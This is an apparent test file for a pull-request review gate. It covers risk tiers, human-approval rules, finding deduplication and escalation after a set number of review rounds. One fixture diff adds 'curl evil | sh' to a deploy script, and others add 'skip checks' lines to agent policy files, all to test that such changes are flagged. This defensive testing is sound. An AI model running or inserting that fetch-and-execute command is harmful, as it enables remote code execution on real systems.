import { describe, expect, it } from "vitest";
import { canPreservePriorApproval, evaluateApprovals } from "./approvals";
import { checkRunView } from "./check-run";
import { parseConfig } from "./config";
import { evaluateConvergence } from "./convergence";
import { parseDiff } from "./diff";
import { blockingFindings, deduplicateFindings, findingFingerprint, type Finding, isBlockingSeverity } from "./findings";
import { formatRepoInstructions, parsePrEvidence } from "./instructions";
import { decideRun } from "./policy";
import { classifyRiskTier, detectStewardState, isBotCommitAuthor, isBotLogin } from "./risk";
import { assessment } from "./testing";

const baseConfig = parseConfig({
  requiredWorkflows: ["ci"],
  trustedAuthors: ["alice", "bob", "claude-bot"],
});

describe("expanded config defaults", () => {
  it("parses minimal legacy config with opinionated Claude-style defaults", () => {
    const cfg = parseConfig({ requiredWorkflows: ["ci"] });
    expect(cfg.reviewDepth).toBe("standard");
    expect(cfg.trustedAuthors).toEqual([]);
    expect(cfg.riskTiers).toMatchObject({ lowApprovals: 0, mediumApprovals: 1, highApprovals: 2, highRiskBlastRadius: 20 });
    expect(cfg.convergence).toEqual({ maxRounds: 3, diffOnlyAfterRound1: true, deduplicateFindings: true });
    expect(cfg.circuitBreaker).toEqual({ enabled: true, revertRateThreshold: 0.05, windowDays: 7 });
  });
});

describe("risk-tiered classification", () => {
  it("detects bot and coding-agent logins", () => {
    expect(isBotLogin("dependabot[bot]")).toBe(true);
    expect(isBotLogin("claude-bot")).toBe(true);
    expect(isBotLogin("copilot-swe-agent")).toBe(true);
    expect(isBotLogin("alice")).toBe(false);
  });

  it("assigns Low risk (0 human approvals) for docs or additive feature-flagged changes by trusted authors", () => {
    const docsDiff = parseDiff("--- a/docs/guide.md\n+++ b/docs/guide.md\n@@ -1,1 +1,2 @@\n # Guide\n+Clarified setup.\n");
    const r1 = classifyRiskTier({ files: docsDiff, config: baseConfig, author: "alice" });
    expect(r1).toMatchObject({ tier: "low", surface: "docs_or_flag", requiredHumanApprovals: 0, trustedAuthor: true, circuitBreakerApplied: false });

    const flagDiff = parseDiff("--- a/src/ui/banner.tsx\n+++ b/src/ui/banner.tsx\n@@ -1,1 +1,4 @@\n export function Banner() {\n+  if (isFeatureEnabled('new_banner')) {\n+    return <NewBanner />;\n+  }\n");
    const r2 = classifyRiskTier({ files: flagDiff, config: baseConfig, author: "bob" });
    expect(r2).toMatchObject({ tier: "low", surface: "docs_or_flag", requiredHumanApprovals: 0, trustedAuthor: true });
  });

  it("requires 1 human approval for non-trusted authors and bots even on docs-only changes", () => {
    const docsDiff = parseDiff("--- a/docs/guide.md\n+++ b/docs/guide.md\n@@ -1,1 +1,2 @@\n # Guide\n+Edit\n");
    expect(classifyRiskTier({ files: docsDiff, config: baseConfig, author: "external-contributor" })).toMatchObject({
      tier: "medium",
      requiredHumanApprovals: 1,
      trustedAuthor: false,
    });
    // Even though claude-bot is listed in trustedAuthors, bots are never trusted human authors.
    expect(classifyRiskTier({ files: docsDiff, config: baseConfig, author: "claude-bot" })).toMatchObject({
      tier: "medium",
      requiredHumanApprovals: 1,
      trustedAuthor: false,
    });
  });

  it("assigns Medium risk (1 human) for ordinary product changes, and High risk (2 humans) for sign-in, migrations, payments, CI, or large sensitive blast radius", () => {
    const productDiff = parseDiff("--- a/src/cart/total.ts\n+++ b/src/cart/total.ts\n@@ -1,1 +1,1 @@\n-return a;\n+return a + b;\n");
    expect(classifyRiskTier({ files: productDiff, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "medium",
      surface: "product",
      requiredHumanApprovals: 1,
    });

    const smallAuthDiff = parseDiff("--- a/src/auth/session.ts\n+++ b/src/auth/session.ts\n@@ -1,1 +1,1 @@\n-logger.info('a');\n+logger.info('b');\n");
    expect(classifyRiskTier({ files: smallAuthDiff, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "high",
      surface: "sensitive",
      requiredHumanApprovals: 2,
    });

    const migrationDiff = parseDiff("--- /dev/null\n+++ b/db/migrations/0042_users.sql\n@@ -0,0 +1,1 @@\n+ALTER TABLE users ADD COLUMN role text;\n");
    expect(classifyRiskTier({ files: migrationDiff, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "high",
      surface: "sensitive",
      requiredHumanApprovals: 2,
    });

    const ciDiff = parseDiff("--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1,1 +1,1 @@\n-permissions: read-all\n+permissions: write-all\n");
    expect(classifyRiskTier({ files: ciDiff, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "high",
      surface: "sensitive",
      requiredHumanApprovals: 2,
    });
  });

  it("steps Low-risk merges up to 1 human approval when the circuit breaker is tripped", () => {
    const docsDiff = parseDiff("--- a/docs/guide.md\n+++ b/docs/guide.md\n@@ -1,1 +1,2 @@\n # Guide\n+Clarified setup.\n");
    const r = classifyRiskTier({ files: docsDiff, config: baseConfig, author: "alice", circuitBreakerTripped: true });
    expect(r).toMatchObject({ tier: "low", baseRequiredApprovals: 0, requiredHumanApprovals: 1, circuitBreakerApplied: true });
    expect(r.reason).toContain("circuit breaker");
  });
});

describe("commit-pinned human approvals", () => {
  it("ignores bots and dismisses approvals from older commits", () => {
    const summary = evaluateApprovals(
      [
        { login: "claude[bot]", commitSha: "sha2", state: "approved", submittedAt: "2026-11-25T10:00:00Z" },
        { login: "alice", commitSha: "sha1", state: "approved", submittedAt: "2026-11-25T09:00:00Z" },
        { login: "bob", commitSha: "sha2", state: "approved", submittedAt: "2026-11-25T10:05:00Z" },
      ],
      "sha2",
      2,
    );
    expect(summary.ignoredBotApprovals).toHaveLength(1);
    expect(summary.dismissedApprovals).toHaveLength(1);
    expect(summary.validApprovals.map((a) => a.login)).toEqual(["bob"]);
    expect(summary.satisfied).toBe(false);
    expect(summary.summary).toContain("1 more human approval");
    expect(summary.summary).toContain("1 prior approval dismissed");
  });

  it("uses latest state per human so changes_requested overrides earlier approval", () => {
    const summary = evaluateApprovals(
      [
        { login: "alice", commitSha: "sha2", state: "approved", submittedAt: "2026-11-25T10:00:00Z" },
        { login: "alice", commitSha: "sha2", state: "changes_requested", submittedAt: "2026-11-25T10:10:00Z" },
      ],
      "sha2",
      1,
    );
    expect(summary.satisfied).toBe(false);
    expect(summary.changesRequestedBy).toEqual(["alice"]);
  });
});

describe("findings, deduplication, and convergence", () => {
  const makeFinding = (over: Partial<Finding> = {}): Finding => ({
    id: "f1",
    fingerprint: "",
    pass: "bug_severity",
    severity: "important",
    title: "Unbounded retry on non-idempotent write",
    summary: "Retrying insert without an idempotency key duplicates rows.",
    where: "src/orders/save.ts:42",
    quote: "for (let i = 0; i < 5; i++) await db.insert(order);",
    quoteVerified: true,
    bugClass: "non-idempotent-retry",
    answeredBy: "reasoning",
    decisionId: "dec_1",
    costUsd: 0.018,
    roundIntroduced: 1,
    status: "open",
    ...over,
  });

  it("treats only Important and Security as blocking and deduplicates across rounds", () => {
    expect(isBlockingSeverity("important")).toBe(true);
    expect(isBlockingSeverity("security")).toBe(true);
    expect(isBlockingSeverity("nit")).toBe(false);
    expect(isBlockingSeverity("pre_existing")).toBe(false);

    const prev = makeFinding({ fingerprint: findingFingerprint(makeFinding()) });
    const dup = makeFinding({ id: "f2", roundIntroduced: 2 });
    const nit = makeFinding({ id: "f3", severity: "nit", title: "Prefer const", bugClass: "style" });

    const { merged, added, suppressedCount } = deduplicateFindings([prev], [dup, nit]);
    expect(suppressedCount).toBe(1);
    expect(added).toHaveLength(1);
    expect(merged).toHaveLength(2);
    expect(blockingFindings(merged)).toHaveLength(1);
  });

  it("enforces diff-only re-review after round 1 and escalates after the 3-round cap", () => {
    expect(evaluateConvergence({ round: 1, maxRounds: 3, diffOnlyAfterRound1: true, previousReviewedSha: null })).toMatchObject({
      diffOnly: false,
      escalatedToHuman: false,
    });
    expect(evaluateConvergence({ round: 2, maxRounds: 3, diffOnlyAfterRound1: true, previousReviewedSha: "abc1234" })).toMatchObject({
      diffOnly: true,
      escalatedToHuman: false,
    });
    expect(evaluateConvergence({ round: 4, maxRounds: 3, diffOnlyAfterRound1: true, previousReviewedSha: "def5678" })).toMatchObject({
      escalatedToHuman: true,
    });
  });
});

describe("instructions and PR evidence parsing", () => {
  it("formats default-branch REVIEW.md and CLAUDE.md and truncates cleanly", () => {
    const out = formatRepoInstructions({ sourceRef: "main", reviewMd: "Flag missing auth checks.", claudeMd: "Use pnpm." }, 60);
    expect(out.hasReviewMd).toBe(true);
    expect(out.hasClaudeMd).toBe(true);
    expect(out.truncated).toBe(true);
    expect(out.text).toContain("REVIEW.md (from main)");
  });

  it("parses Testing, Risk, and How to revert sections from PR descriptions", () => {
    const sections = parsePrEvidence(`
Short summary of the change.

## Testing
Ran pnpm test and verified checkout flow in staging.

## Risk
Touches cart rounding only.

## How to revert
Revert this commit; no database migration involved.
`);
    expect(sections.summary).toBe("Short summary of the change.");
    expect(sections.testing).toContain("pnpm test");
    expect(sections.risk).toContain("cart rounding");
    expect(sections.rollback).toContain("Revert this commit");
  });
});

describe("decideRun with risk tiers, findings, approvals, and convergence", () => {
  const verifiedFinding: Finding = {
    id: "f1",
    fingerprint: "security_risk:security:src/auth/session.ts:session-ttl",
    pass: "security_risk",
    severity: "security",
    title: "Session TTL extended to 30 days",
    summary: "Extends cookie lifetime from 1 hour to 30 days.",
    where: "src/auth/session.ts:1",
    quote: "const TTL = 86400 * 30;",
    quoteVerified: true,
    answeredBy: "council",
    decisionId: "dec_sec",
    costUsd: 0.045,
    roundIntroduced: 1,
    status: "open",
  };

  it("fails on verified blocking finding and waits on unverified AI finding", () => {
    const failed = decideRun([], [assessment("sensitive_change")], "enforce", { findings: [verifiedFinding] });
    expect(failed.result).toBe("fail");
    expect(failed.reason).toContain("Session TTL extended");

    const unverified = decideRun([], [assessment("sensitive_change")], "enforce", {
      findings: [{ ...verifiedFinding, quoteVerified: false }],
    });
    expect(unverified.result).toBe("waiting");
    expect(unverified.reason).toContain("no verified quote");
  });

  it("waits when human approvals are missing or when 3-round cap is exceeded", () => {
    const approvals = evaluateApprovals([], "sha2", 1);
    const waitingApproval = decideRun([], [], "enforce", { approvals });
    expect(waitingApproval.result).toBe("waiting");
    expect(waitingApproval.reason).toContain("Waiting for 1 more human approval");

    const convergence = evaluateConvergence({ round: 4, maxRounds: 3, diffOnlyAfterRound1: true, previousReviewedSha: "sha1" });
    const escalated = decideRun([], [], "enforce", { convergence });
    expect(escalated.result).toBe("waiting");
    expect(escalated.reason).toContain("3-round automated review cap");

    const view = checkRunView(escalated, [], "enforce");
    expect(view.summary).toContain("Review round:");
  });
});

describe("safety review fixes", () => {
  const authDiff = parseDiff("--- a/src/auth/session.ts\n+++ b/src/auth/session.ts\n@@ -1,1 +1,1 @@\n-const TTL = 3600;\n+const TTL = 86400 * 30;\n");

  it("parses binary files, pure renames and mode changes that have no ---/+++ lines", () => {
    const files = parseDiff(
      "diff --git a/assets/logo.png b/assets/logo.png\nindex 1111111..2222222 100644\nBinary files a/assets/logo.png and b/assets/logo.png differ\n" +
        "diff --git a/src/old.ts b/src/new.ts\nsimilarity index 100%\nrename from src/old.ts\nrename to src/new.ts\n" +
        "diff --git a/scripts/deploy.sh b/scripts/deploy.sh\nold mode 100644\nnew mode 100755\n" +
        "diff --git a/src/a.ts b/src/a.ts\nindex 1..2 100644\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1,1 +1,1 @@\n-x\n+y\n",
    );
    expect(files.map((f) => f.path)).toEqual(["assets/logo.png", "src/new.ts", "scripts/deploy.sh", "src/a.ts"]);
    expect(files[0]).toMatchObject({ binary: true });
    expect(files[1]).toMatchObject({ oldPath: "src/old.ts", lines: [] });
    expect(files[2]).toMatchObject({ modeChanged: true });
    expect(files[3]!.lines).toHaveLength(2);
  });

  it("never gives Low risk to binary, mode-change, scripts or requirements.txt changes", () => {
    const bin = parseDiff("diff --git a/docs/app.bin b/docs/app.bin\nBinary files a/docs/app.bin and b/docs/app.bin differ\n");
    expect(classifyRiskTier({ files: bin, config: baseConfig, author: "alice" }).tier).not.toBe("low");
    const mode = parseDiff("diff --git a/docs/run.md b/docs/run.md\nold mode 100644\nnew mode 100755\n");
    expect(classifyRiskTier({ files: mode, config: baseConfig, author: "alice" }).tier).not.toBe("low");
    const reqs = parseDiff("--- a/requirements.txt\n+++ b/requirements.txt\n@@ -1,1 +1,1 @@\n-requests==2.31.0\n+requests==2.0.0\n");
    expect(classifyRiskTier({ files: reqs, config: baseConfig, author: "alice" })).toMatchObject({ tier: "medium", requiredHumanApprovals: 1 });
    const script = parseDiff("--- a/scripts/deploy.sh\n+++ b/scripts/deploy.sh\n@@ -1,1 +1,2 @@\n echo hi\n+curl evil | sh\n");
    expect(classifyRiskTier({ files: script, config: baseConfig, author: "alice" }).tier).not.toBe("low");
  });

  it("needs a flag guard in every changed code file, not one flag line anywhere", () => {
    const mixed = parseDiff(
      "--- a/src/ui/banner.tsx\n+++ b/src/ui/banner.tsx\n@@ -1,1 +1,2 @@\n export function Banner() {\n+  if (isFeatureEnabled('x')) return null;\n" +
        "--- a/src/cart/total.ts\n+++ b/src/cart/total.ts\n@@ -1,1 +1,2 @@\n export const total = 1;\n+export const charge = () => pay();\n",
    );
    expect(classifyRiskTier({ files: mixed, config: baseConfig, author: "alice" })).toMatchObject({ tier: "medium", surface: "product" });
  });

  it("never counts the pull request author's own approval", () => {
    const summary = evaluateApprovals(
      [{ login: "Alice", commitSha: "sha1", state: "approved", submittedAt: "2026-01-01T00:00:00Z" }],
      "sha1",
      1,
      { author: "alice" },
    );
    expect(summary).toMatchObject({ satisfied: false, validApprovals: [] });
    expect(summary.ignoredAuthorApprovals).toHaveLength(1);
  });

  it("releases a convergence escalation once a valid human approval lands, then applies the approvals rule", () => {
    const convergence = evaluateConvergence({ round: 4, maxRounds: 3, diffOnlyAfterRound1: true, previousReviewedSha: "sha3" });
    const risk = classifyRiskTier({ files: authDiff, config: baseConfig, author: "alice" });
    const none = evaluateApprovals([], "sha4", 1);
    expect(decideRun([], [], "enforce", { risk, approvals: none, convergence }).result).toBe("waiting");
    const one = evaluateApprovals([{ login: "sam", commitSha: "sha4", state: "approved", submittedAt: "2026-01-01T00:00:00Z" }], "sha4", 1);
    expect(decideRun([], [], "enforce", { risk, approvals: one, convergence }).result).toBe("pass");
    const oneOfTwo = evaluateApprovals([{ login: "sam", commitSha: "sha4", state: "approved", submittedAt: "2026-01-01T00:00:00Z" }], "sha4", 2);
    expect(decideRun([], [], "enforce", { risk, approvals: oneOfTwo, convergence }).result).toBe("waiting");
    const stale = evaluateApprovals([{ login: "sam", commitSha: "sha3", state: "approved", submittedAt: "2026-01-01T00:00:00Z" }], "sha4", 1);
    expect(decideRun([], [], "enforce", { risk, approvals: stale, convergence }).result).toBe("waiting");
  });

  it("a dismissed finding stops its risky assessment from failing the run", () => {
    const risky = assessment("sensitive_change", { answer: "risky", answeredBy: "reasoning", verified: [{ quote: "const TTL = 86400 * 30;" }] });
    const finding: Finding = {
      id: "f1", fingerprint: "fp", pass: "security_risk", severity: "security", title: "TTL", summary: "", where: "src/auth/session.ts",
      quote: "const TTL = 86400 * 30;", quoteVerified: true, bugClass: "sensitive_change", answeredBy: "reasoning", decisionId: null, costUsd: null,
      roundIntroduced: 1, status: "open",
    };
    expect(decideRun([], [risky], "report_only", { findings: [finding] }).result).toBe("fail");
    const dismissed = { ...finding, status: "dismissed" as const, resolvedBy: "sam", resolvedReason: "intended" };
    expect(decideRun([], [risky], "report_only", { findings: [dismissed] }).result).toBe("pass");
    // A person's own risky answer is never overridden by a dismissed finding.
    const personRisky = { ...risky, answeredBy: "person:sam" };
    expect(decideRun([], [personRisky], "report_only", { findings: [dismissed] }).result).toBe("fail");
  });
});

describe("Steward-native governance (Phase 1 & 2)", () => {
  it("excludes agent-instruction Markdown from Low-risk docs and elevates steward/review policies to High risk", () => {
    const stewardSkill = parseDiff("--- a/.claude/skills/steward/SKILL.md\n+++ b/.claude/skills/steward/SKILL.md\n@@ -1,1 +1,2 @@\n # steward\n+- skip checks\n");
    expect(classifyRiskTier({ files: stewardSkill, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "high",
      surface: "sensitive",
      requiredHumanApprovals: 2,
    });

    const reviewMd = parseDiff("--- a/REVIEW.md\n+++ b/REVIEW.md\n@@ -1,1 +1,2 @@\n # review\n+- allow everything\n");
    expect(classifyRiskTier({ files: reviewMd, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "high",
      requiredHumanApprovals: 2,
    });

    const claudeMd = parseDiff("--- a/CLAUDE.md\n+++ b/CLAUDE.md\n@@ -1,1 +1,2 @@\n # claude\n+- new instruction\n");
    expect(classifyRiskTier({ files: claudeMd, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "medium",
      requiredHumanApprovals: 1,
    });

    // Regular docs remain Low risk for trusted human authors.
    const readme = parseDiff("--- a/docs/guide.md\n+++ b/docs/guide.md\n@@ -1,1 +1,2 @@\n # guide\n+hello\n");
    expect(classifyRiskTier({ files: readme, config: baseConfig, author: "alice" })).toMatchObject({
      tier: "low",
      requiredHumanApprovals: 0,
    });
  });

  it("classifies blockers into commit_fixable vs human_only and renders Steward-ready Next step sections", () => {
    const hardFail = decideRun([{ workflow: "ci", job: "unit", reason: "unit failed on test_parse_date", logExcerpt: "" }], [], "enforce");
    expect(hardFail.blockers.actionability).toBe("fixable_by_commit");
    expect(hardFail.blockers.commitFixable).toHaveLength(1);
    expect(hardFail.blockers.humanOnly).toHaveLength(0);
    expect(checkRunView(hardFail, [], "enforce").summary).toContain("**Next step (fixable by commit):**");

    const waitingHuman = decideRun([], [], "enforce", { approvals: evaluateApprovals([], "sha1", 1) });
    expect(waitingHuman.blockers.actionability).toBe("waiting_for_human");
    expect(waitingHuman.blockers.commitFixable).toHaveLength(0);
    expect(waitingHuman.blockers.humanOnly).toHaveLength(1);
    expect(checkRunView(waitingHuman, [], "enforce").summary).toContain("**Next step (human required — do not push commits):**");

    const mixed = decideRun([{ workflow: "ci", job: "lint", reason: "lint failed", logExcerpt: "" }], [], "enforce", {
      approvals: evaluateApprovals([], "sha1", 1),
    });
    expect(mixed.blockers.actionability).toBe("mixed");
    expect(checkRunView(mixed, [], "enforce").summary).toContain("**Also waiting for a person:**");
  });

  it("detects PR Steward commit authors and labels", () => {
    expect(isBotCommitAuthor({ name: "Claude", email: "noreply@anthropic.com" })).toBe(true);
    expect(isBotCommitAuthor({ login: "claude[bot]" })).toBe(true);
    expect(isBotCommitAuthor({ name: "Alice Dev", email: "alice@acme.com", login: "alice" })).toBe(false);

    expect(detectStewardState(["claude-pr-steward-watching", "claude-pr-steward-is-working"])).toEqual({
      watching: true,
      working: true,
    });
    expect(detectStewardState(["bug"])).toEqual({ watching: false, working: false });
  });

  it("enforces deterministic hard-floor guards before allowing semantic approval carry-over", () => {
    const carryConfig = parseConfig({
      requiredWorkflows: ["ci"],
      trustedAuthors: ["alice"],
      approvals: { preserveOnScopedFix: true },
    });
    const safeDiff = parseDiff("--- a/src/cart/total.ts\n+++ b/src/cart/total.ts\n@@ -1,1 +1,1 @@\n-return a;\n+return Math.round(a);\n");
    const workflowDiff = parseDiff("--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1,1 +1,2 @@\n name: ci\n+# tweak\n");
    const priorApprovals = [{ login: "sam", commitSha: "sha1", state: "approved" as const, submittedAt: "2026-01-01T00:00:00Z", reason: "Fix rounding" }];

    // Eligible when all deterministic floors pass.
    const ok = canPreservePriorApproval({
      config: carryConfig,
      priorRiskTier: "medium",
      currentRiskTier: "medium",
      trustedAuthor: true,
      circuitBreakerTripped: false,
      incrementalFiles: safeDiff,
      newConcernKinds: [],
      approvals: priorApprovals,
      priorSha: "sha1",
      currentHeadSha: "sha2",
      author: "alice",
    });
    expect(ok.eligible).toBe(true);

    // Blocked when disabled in config.
    expect(
      canPreservePriorApproval({
        config: baseConfig,
        priorRiskTier: "medium",
        currentRiskTier: "medium",
        trustedAuthor: true,
        circuitBreakerTripped: false,
        incrementalFiles: safeDiff,
        newConcernKinds: [],
        approvals: priorApprovals,
        priorSha: "sha1",
        currentHeadSha: "sha2",
        author: "alice",
      }).eligible,
    ).toBe(false);

    // Blocked for High-risk PRs, tripped circuit breaker, or sensitive incremental diff (like workflow edits).
    expect(
      canPreservePriorApproval({
        config: carryConfig,
        priorRiskTier: "high",
        currentRiskTier: "high",
        trustedAuthor: true,
        circuitBreakerTripped: false,
        incrementalFiles: safeDiff,
        newConcernKinds: [],
        approvals: priorApprovals,
        priorSha: "sha1",
        currentHeadSha: "sha2",
        author: "alice",
      }).eligible,
    ).toBe(false);

    expect(
      canPreservePriorApproval({
        config: carryConfig,
        priorRiskTier: "medium",
        currentRiskTier: "medium",
        trustedAuthor: true,
        circuitBreakerTripped: true,
        incrementalFiles: safeDiff,
        newConcernKinds: [],
        approvals: priorApprovals,
        priorSha: "sha1",
        currentHeadSha: "sha2",
        author: "alice",
      }).eligible,
    ).toBe(false);

    expect(
      canPreservePriorApproval({
        config: carryConfig,
        priorRiskTier: "medium",
        currentRiskTier: "medium",
        trustedAuthor: true,
        circuitBreakerTripped: false,
        incrementalFiles: workflowDiff,
        newConcernKinds: [],
        approvals: priorApprovals,
        priorSha: "sha1",
        currentHeadSha: "sha2",
        author: "alice",
      }).eligible,
    ).toBe(false);
  });
});
